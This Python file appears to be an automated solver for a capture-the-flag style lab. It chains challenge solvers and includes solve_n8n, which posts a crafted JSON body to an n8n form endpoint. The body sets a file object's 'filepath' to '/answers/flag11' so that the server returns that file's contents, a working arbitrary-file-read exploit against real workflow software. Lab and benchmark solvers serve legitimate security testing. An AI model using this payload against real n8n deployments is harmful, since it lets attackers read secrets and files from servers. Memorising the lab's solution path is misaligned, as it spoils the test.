import sys
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parent))
import common as C
from common import *
import base64
import io
import json
import re
import select
import socket
import struct
import time
import urllib.parse
import uuid
import zipfile


def solve_n8n():
    body = {"data": {}, "files": {"document": {
        "filepath": "/answers/flag11", "originalFilename": "x.txt",
        "mimetype": "text/plain", "size": 1}}}
    st, r = gw_call(2, "l2-n8n", 5678, "/form/vulnerable-form", "POST",
                    {"Content-Type": "application/json"}, body)
    return find_flag(r)


def solve(meta):
    for m in sorted([x for x in meta if x["zone"] == 2 and not x["hidden"]
                     and x["kind"] not in BRANCH_KINDS
                     and not x["svc"].startswith("b")],
                    key=lambda x: int(x["id"][4:])):
        solve_standard(2, m["svc"], m["id"], m["kind"], m["path"],
                       service_call(2, m["svc"]))
    if not C.TOKENS.get(3):
        C.reveal_for(2, *C.REVEAL_OF[2])
    f = solve_n8n()
    if f:
        C.RESULTS["flag11"] = f
